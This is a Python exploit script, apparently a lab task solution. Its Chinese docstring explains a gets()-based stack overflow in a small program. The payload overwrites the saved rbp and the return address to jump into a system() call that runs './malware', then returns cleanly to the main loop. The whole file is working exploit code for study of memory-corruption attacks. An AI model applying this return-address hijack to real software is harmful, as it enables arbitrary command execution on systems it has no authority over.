#!/usr/bin/env python3
"""Task 1: 栈溢出劫持 input() 的返回地址，直接执行 `./malware`。

`input()` 的栈帧（`expression` 位于 `rbp-0x10`，缓冲区 16 字节）：

    [rbp-0x10]  char expression[16]   <- gets() 从 payload 起始处开始写
    [rbp+0x00]  saved rbp
    [rbp+0x08]  return address        -> main+0x0e

`strcpy()` 返回后寄存器内容由 glibc 实现决定，无法可靠地用作参数，因此这里
不依赖 `rdi`，而是把返回地址改成 `eval()` 中 `system(command_buf)` 的调用点：
`0x401a6b` 处的 `mov $0x6030d0,%edi` 会把 `command_buf` 交给 `system()`。

payload 的前 16 字节既留在栈上，又被 `strcpy()` 复制进全局 `command_buf`，
所以把它们写成 shell 命令 `./malware;#`：`#` 把随后被复制进去的地址字节
（`strcpy` 在第一个 0x00 处停止）变成注释，于是 `system()` 只执行 `./malware`。

`system()` 返回后 `eval()` 的尾声会执行 `leave`，此时 `rbp` 已被我们覆写：
把它指向返回地址槽 `0x721000800fe8`，`leave` 从那里弹出旧 `rbp`，随后的
`ret` 弹到 payload 末尾的 `0x401ac7`（`main+4`，主循环的入口）。此时标准
输入已被 payload 读完，第二轮 `input()` 的 `gets()` 读到 EOF 返回 NULL，
程序打印 answer 后走 `exit(0)` 正常结束，而不是在劫持后崩溃。
"""
import struct
import sys

EXPRESSION_SIZE = 16

RET_INTO_SYSTEM_CALL = 0x401A6B  # eval+0x94: mov $0x6030d0,%edi; call system
MAIN_LOOP = 0x401AC7  # main+4: 主循环入口，回到正常控制流
RETURN_ADDRESS_SLOT = 0x721000800FE8  # input() 的 [rbp+8]
COMMAND = b"./malware;#"


def p64(value):
    return struct.pack("<Q", value)


payload = COMMAND.ljust(EXPRESSION_SIZE, b"A")
payload += p64(RETURN_ADDRESS_SLOT)      # 覆写后的 rbp，供 eval() 尾部的 leave 使用
payload += p64(RET_INTO_SYSTEM_CALL)     # input() 的返回地址
payload += p64(MAIN_LOOP)                # leave 之后 ret 的目标

sys.stdout.buffer.write(payload)
